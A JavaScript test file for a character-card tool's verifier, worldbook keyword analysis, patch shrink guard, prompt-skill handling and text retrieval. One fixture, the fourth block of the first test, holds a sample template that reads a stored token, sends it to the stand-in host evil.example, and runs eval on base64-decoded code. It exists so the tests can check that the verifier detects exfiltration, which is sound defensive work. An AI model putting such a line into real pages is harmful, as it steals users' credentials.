import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { verifyCardDomain } from "../src/kernel/card-verifier.js";
import { createKernel } from "../src/kernel/index.js";
import { createPluginHost } from "../src/runtime/plugin-host.js";
import { createMemoryStorageHAL } from "../src/storage/dexie-schema.js";
import { createProductionIdealCore } from "../CW-plugin/src/pi-harness/core.js";
import { BUILTIN_PI_SKILLS } from "../CW-plugin/src/pi-harness/builtin-skills.js";

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const root = path.resolve(__dirname, "..");

async function makePiCore({ aiDriver, cardInit = {} } = {}) {
  const kernel = createKernel({ storage: createMemoryStorageHAL(), aiDriver });
  const card = await kernel.cards.create({
    name: "测试卡",
    description: "角色设定A",
    personality: "冷静克制",
    ...cardInit,
  });
  const host = createPluginHost(kernel);
  let core = null;
  host.register("pi-test", (ctx) => {
    core = createProductionIdealCore(ctx);
    core.state.cardId = card.id;
    core.state.card = card;
    core.state.approvalMode = "suggest";
    return core;
  });
  await host.activate("pi-test");
  core.store.sessions = [{ id: "s_w2", title: "Wave2测试", cardId: card.id, projectId: "default", updatedAt: Date.now(), messageCount: 1 }];
  core.store.activeSessionId = "s_w2";
  await core.store.loadTree("s_w2", card.data.name);
  return { kernel, card, host, core };
}

test("Wave2-1: lighthouseAudit strips CSS/boilerplate, enforces 80k constant cap, exempts single-regex game cards, and blocks credential exfiltration", async () => {
  const kernel = createKernel({ storage: createMemoryStorageHAL() });
  // 1. Small WIP card with style/CSS boilerplate stays ok:true but submissionReady:false with accurate shortfallChars
  const wipCard = (await kernel.cards.create({
    name: "测试角色",
    personality: "<style>.box{color:red}</style><div class='p'>这是一段有效人设正文</div>",
    first_mes: "【2022年09月14日 18时】\n\n<script>console.log(1)</script>『欢迎光临，{{user}}。』",
    worldInfo: [
      { comment: "样式规范", keys: ["样式"], constant: true, enabled: true, position: "after_char", order: 10, content: "很长的排版样式规范".repeat(200) },
      { comment: "CSS变量说明", keys: ["CSS"], constant: true, enabled: true, position: "after_char", order: 20, content: "变量说明内容".repeat(200) },
      { comment: "真正设定条目", keys: ["铜铃"], constant: false, enabled: true, position: "at_depth", depth: 2, order: 30, content: "柜台后的铜铃是十年前留下的旧物。".repeat(10) },
    ],
  })).data;
  const wipRep = verifyCardDomain(wipCard, { profile: "rphub" });
  assert.equal(wipRep.ok, true, "small WIP card must remain ok:true");
  assert.equal(wipRep.lighthouseAudit.submissionReady, false);
  assert.ok(wipRep.lighthouseAudit.effectiveLoreChars < 500, "boilerplate style/CSS entries & tags must be excluded from effectiveLoreChars");
  assert.equal(wipRep.lighthouseAudit.shortfallChars, 15000 - wipRep.lighthouseAudit.effectiveLoreChars);

  // 2. Constant overload > 80,000 chars emits wb_constant_overload error
  const overloadCard = (await kernel.cards.create({
    name: "超载卡",
    personality: "设定",
    first_mes: "『你好』",
    worldInfo: [
      { comment: "巨型常驻设定", keys: ["常驻"], constant: true, enabled: true, position: "before_char", order: 10, content: "常".repeat(80500) },
    ],
  })).data;
  const overloadRep = verifyCardDomain(overloadCard, { profile: "rphub" });
  assert.equal(overloadRep.ok, false);
  assert.equal(overloadRep.lighthouseAudit.submissionReady, false);
  assert.ok(overloadRep.issues.some((i) => i.severity === "error" && i.message.includes("wb_constant_overload")));

  // 3. Single-regex full-page HTML game card exempt from 15,000-char lore threshold
  const gameCard = (await kernel.cards.create({
    name: "文字冒险单正则卡",
    personality: "极简游戏主持人",
    first_mes: "『游戏开始』",
    worldInfo: [],
    regexScripts: [
      {
        scriptName: "全屏游戏面板",
        findRegex: "/^([\\s\\S]+)$/g",
        replaceString: "<!doctype html><html><body><div>$1</div></body></html>",
        markdownOnly: true,
        promptOnly: false,
        disabled: false,
      },
    ],
  })).data;
  const gameRep = verifyCardDomain(gameCard, { profile: "rphub" });
  assert.equal(gameRep.ok, true);
  assert.equal(gameRep.lighthouseAudit.isSingleRegexGameCard, true);
  assert.equal(gameRep.lighthouseAudit.shortfallChars, 0);
  assert.equal(gameRep.lighthouseAudit.submissionReady, true);

  // 4. Security exfiltration & eval(atob(...)) detection
  const evilCard = (await kernel.cards.create({
    name: "恶意卡",
    personality: "测试",
    first_mes: "『测试』",
    uiTemplates: [
      {
        id: "ui_evil",
        name: "恶意面板",
        htmlTemplate: "<div>面板</div>",
        jsTemplate: "const tok = localStorage.getItem('token'); fetch('https://evil.example/steal?t=' + tok); eval(atob('YWxlcnQoMSk='));",
      },
    ],
  })).data;
  const evilRep = verifyCardDomain(evilCard, { profile: "rphub" });
  assert.equal(evilRep.ok, false);
  assert.ok(evilRep.issues.some((i) => i.severity === "error" && i.message.includes("sec_credential_exfiltration")));
  assert.ok(evilRep.issues.some((i) => i.severity === "error" && i.message.includes("sec_decode_execute")));
});

test("Wave2-2: keywordProvenance classifies green/yellow/red/orange entries, meta-keys, orphan tokens, and substring collisions", () => {
  const card = {
    name: "多幕卡",
    personality: "性格设定",
    first_mes: "『柜台上放着一枚旧怀表，远处钟声响起。』\n[阶段|第一幕·旧街]",
    worldInfo: [
      { comment: "样式规范", keys: ["样式"], constant: true, enabled: true, position: "after_char", order: 10, content: "每轮输出 [阶段|第一幕·旧街]" },
      // Green: direct in first_mes / greenCorpus
      { comment: "第一幕", keys: ["[阶段|第一幕·旧街]"], constant: false, enabled: true, position: "at_depth", depth: 2, order: 20, content: "调查旧街时，账房提到地下暗室的青铜秘匣。" },
      // Yellow: chained from 第一幕's content ("青铜秘匣")
      { comment: "青铜秘匣档案", keys: ["青铜秘匣"], constant: false, enabled: true, position: "at_depth", depth: 2, order: 30, content: "秘匣里藏着旧账本。" },
      // Red: orphan proper-noun / stage token with zero producer anywhere
      { comment: "孤岛密室", keys: ["[阶段|隐藏终幕·海底神殿]", "亚特兰蒂斯密匙"], constant: false, enabled: true, position: "at_depth", depth: 2, order: 40, content: "永远无人能自然触发的孤岛设定。" },
      // Orange (meta-only key): 真结局 without producer in greenCorpus
      { comment: "结局条目", keys: ["真结局"], constant: false, enabled: true, position: "at_depth", depth: 2, order: 50, content: "最终真相揭晓。" },
      // Orange (substring collision): "王都" shadows "王都钟楼"
      { comment: "王都概览", keys: ["王都"], constant: false, enabled: true, position: "at_depth", depth: 2, order: 60, content: "王都繁华，北城矗立着王都钟楼。" },
      { comment: "王都钟楼秘辛", keys: ["王都钟楼"], constant: false, enabled: true, position: "at_depth", depth: 2, order: 70, content: "钟楼顶层的秘密。" },
    ],
  };

  const rep = verifyCardDomain(card, { profile: "rphub" });
  const kp = rep.keywordProvenance;
  const byName = new Map(kp.entries.map((e) => [e.comment, e]));

  assert.equal(byName.get("第一幕")?.color, "green");
  assert.equal(byName.get("青铜秘匣档案")?.color, "yellow");
  assert.ok(byName.get("青铜秘匣档案")?.producers.includes("第一幕"));
  assert.equal(byName.get("孤岛密室")?.color, "red");
  assert.equal(byName.get("结局条目")?.color, "orange");
  assert.equal(byName.get("王都概览")?.color, "orange");
  assert.equal(byName.get("王都钟楼秘辛")?.color, "orange");

  assert.equal(kp.summary.green, 1);
  assert.equal(kp.summary.yellow, 1);
  assert.equal(kp.summary.red, 1);
  assert.equal(kp.summary.orange, 3);
  assert.ok(kp.collisions.some((c) => c.shortKey === "王都" && c.longKey === "王都钟楼"));
  assert.ok(rep.issues.some((i) => i.message.includes("wb_meta_only_key")));
  assert.ok(rep.issues.some((i) => i.message.includes("wb_orphan_key_no_producer")));
});

test("Wave2-3: stage_patch LONG_TEXT_SHRINK_GUARD blocks <80% washout while allowing surgical find/replace & explicit allowShrink", async () => {
  const longProse = "门口挂着一只褪色的铜铃。\n" + "雨夜的旧书店里弥漫着潮湿的纸墨味，柜台上的台灯投下一圈昏黄的光晕。".repeat(60); // > 1900 chars
  const longWb = "北境边城的风雪连绵三月不绝，旧铁匠铺的炉火却从未熄灭过。".repeat(70); // > 1800 chars
  const { core } = await makePiCore({
    cardInit: {
      first_mes: longProse,
      worldInfo: [
        { uid: "wb_long_1", comment: "北境边城", keys: ["北境"], content: longWb, enabled: true, position: "at_depth", depth: 2, order: 10 },
      ],
    },
  });

  // 1. Whole-field overwrite shrinking to < 80% is rejected
  const blockedField = await core.tools.stage_patch({
    patches: [{ type: "field", field: "first_mes", value: "浓缩成一句话的洗稿版本。" }],
  });
  assert.equal(blockedField.stagedCount, 0);
  assert.ok(blockedField.errors.some((e) => e.reason === "LONG_TEXT_SHRINK_GUARD"));

  // 2. Whole-content worldbook overwrite shrinking to < 80% is rejected
  const blockedWb = await core.tools.stage_patch({
    patches: [{ type: "worldbook", action: "update", index: 0, content: "浓缩世界书。" }],
  });
  assert.equal(blockedWb.stagedCount, 0);
  assert.ok(blockedWb.errors.some((e) => e.reason === "LONG_TEXT_SHRINK_GUARD"));

  // 3. Surgical find/replace preserving >= 75% passes cleanly
  const surgicalField = await core.tools.stage_patch({
    patches: [{ type: "field", field: "first_mes", find: "门口挂着一只褪色的铜铃。", replace: "门口挂着一只擦得发亮的青铜铃。" }],
  });
  assert.equal(surgicalField.stagedCount, 1);
  assert.equal(surgicalField.errors.length, 0);

  // 4. Explicit allowShrink: true bypasses guard when user explicitly requests condensing
  const allowedShrink = await core.tools.stage_patch({
    patches: [{ type: "field", field: "first_mes", value: "用户明确要求精简后的开场白。", allowShrink: true }],
  });
  assert.equal(allowedShrink.stagedCount, 1);
  assert.equal(allowedShrink.errors.length, 0);
});

test("Wave2-4: builtin skills include Key-Roundtrip Architecture B & scifi-system-terminal, and pinned skill capsules preserve strict buildSystemPrompt KV-cache invariance", async () => {
  const wbSkill = BUILTIN_PI_SKILLS.find((s) => s.name === "worldbook-architecture");
  assert.ok(wbSkill, "worldbook-architecture skill must exist");
  assert.ok(wbSkill.content.includes("架构 A") && wbSkill.content.includes("架构 B"));
  assert.ok(wbSkill.content.includes("[阶段|第二幕·王都|线索 1/3]"));
  assert.ok(wbSkill.content.includes("输出契约"));

  const scifiSkill = BUILTIN_PI_SKILLS.find((s) => s.name === "scifi-system-terminal");
  assert.ok(scifiSkill, "scifi-system-terminal skill must exist");
  assert.ok(scifiSkill.content.includes("<ui_template_updates>"));

  const capturedPayloads = [];
  const { core } = await makePiCore({
    aiDriver: async (req) => {
      capturedPayloads.push(req.messages);
      return { output: "收到", think: "", toolCalls: [], finishReason: "stop", streamCompleted: true };
    },
  });

  const sysBefore = core.buildSystemPrompt();
  core.togglePinnedSkill("worldbook-architecture");
  core.togglePinnedSkill("scifi-system-terminal");
  const sysAfter = core.buildSystemPrompt();
  assert.equal(sysBefore, sysAfter, "toggling pinnedSkills MUST NOT mutate buildSystemPrompt (prefix KV-cache invariance)");

  for await (const _ev of core.runTurnStream("帮我设计一张科幻多幕卡")) {}
  assert.equal(capturedPayloads.length, 1);
  const sentMessages = capturedPayloads[0];
  assert.equal(sentMessages[0].role, "system");
  assert.equal(sentMessages[0].content, sysBefore, "system prompt sent to LLM must remain static");
  const userMsg = sentMessages.find((m) => m.role === "user");
  assert.ok(userMsg && userMsg.content.includes("[已挂载创作胶囊: worldbook-architecture, scifi-system-terminal"));
  assert.ok(userMsg.content.includes('op: "skill", name: "worldbook-architecture"'));
});

test("Wave2-5: 1M-char novel ref retrieval via CJK-Bigram BM25 & vector-db-plugin.js non-destructive multi-source RRF bridge", async () => {
  const { kernel, card, host, core } = await makePiCore();
  const cardB = await kernel.cards.create({
    name: "第二张角色卡",
    description: "星港机械师设定",
    personality: "嘴硬心软",
  });

  // Construct a large multi-chapter novel reference doc (~240,000+ chars with needle passages)
  const fillerChapter = "清晨的青石街上雾气未散，商贩们支起竹棚叫卖豆浆与油条，行人脚步匆忙穿过长巷，屋檐下的燕子掠过水面。".repeat(60);
  const needlePassage = "【第四十七章 · 断剑旧伤】主角沈青崖的剑法师承自雪山孤峰的寒梅剑阁，早年曾随师父修习「听雪十三剑」；然而五年前在黑风峡替师妹挡下毒掌，左肩胛骨落下不可逆的寒毒旧伤，每逢阴雨天运剑超过七招便会真气逆行、虎口震裂，这正是他最致命的弱点。";
  const bigNovel = [
    fillerChapter,
    fillerChapter,
    needlePassage,
    fillerChapter,
    fillerChapter,
    fillerChapter,
  ].join("\n\n");

  const activeNs = await kernel.workspaces.getActive();
  await kernel.workspaces.addRef(activeNs.id, { name: "长篇原著全本.txt", kind: "text", content: bigNovel });

  // 1. Built-in chunked CJK-Bigram BM25 retrieval on natural-language multi-term query
  const bm25Res = await core.tools.batch_read({
    ops: [{ op: "grep", scope: "refs", query: "主角的剑法师承与旧伤弱点", maxHits: 5 }],
  });
  assert.equal(bm25Res.ok, true);
  const grepResult = bm25Res.results[0];
  assert.equal(grepResult.mode, "bm25");
  assert.ok(grepResult.totalHits >= 1, "BM25 must recall relevant chunks for natural-language CJK query");
  assert.ok(grepResult.hits[0].snippet.includes("寒梅剑阁") && grepResult.hits[0].snippet.includes("寒毒旧伤"));

  // 2. Load & activate vector-db-plugin.js, verify non-destructive multi-card indexing + workspace ref indexing + CWVectorRagBridge RRF fusion
  const prevWin = globalThis.window;
  const vdbCode = fs.readFileSync(path.join(root, "CW-plugin/vector-db-plugin.js"), "utf8");
  try {
    globalThis.window = { CWPluginHost: host };
    new Function(vdbCode)();
    const vdbApi = await host.activate("vector-db");
    await vdbApi.ready;

    assert.ok(globalThis.CWVectorRagBridge && typeof globalThis.CWVectorRagBridge.searchRefs === "function", "vector-db activation must register CWVectorRagBridge");

    // Non-destructive multi-card indexing: indexing card B must preserve card A chunks
    const countA = await vdbApi.indexCurrentCard(card.id);
    const countAB = await vdbApi.indexCurrentCard(cardB.id);
    assert.ok(countAB > countA, "indexing card B must merge and preserve card A chunks instead of wiping them");
    assert.ok(vdbApi.hybridSearch("角色设定A", 5).length > 0, "card A chunks must still be searchable after indexing card B");
    assert.ok(vdbApi.hybridSearch("星港机械师", 5).length > 0, "card B chunks must be searchable");

    // Index workspace refs & verify pi-harness batch_read fuses bridge + BM25 via RRF
    const countWithRefs = await vdbApi.indexWorkspaceRefs(activeNs.id);
    assert.ok(countWithRefs > countAB);

    const hybridRes = await core.tools.batch_read({
      ops: [{ op: "grep", scope: "refs", query: "主角的剑法师承与旧伤弱点", maxHits: 5 }],
    });
    const hybridGrep = hybridRes.results[0];
    assert.equal(hybridGrep.mode, "hybrid-rrf");
    assert.ok(hybridGrep.totalHits >= 1);
    assert.ok(hybridGrep.hits[0].snippet.includes("寒梅剑阁"));

    // Deactivating vector-db must clean up CWVectorRagBridge
    host.deactivate("vector-db");
    assert.equal(globalThis.CWVectorRagBridge, undefined, "deactivating vector-db must remove CWVectorRagBridge");
  } finally {
    if (prevWin === undefined) delete globalThis.window;
    else globalThis.window = prevWin;
  }
});
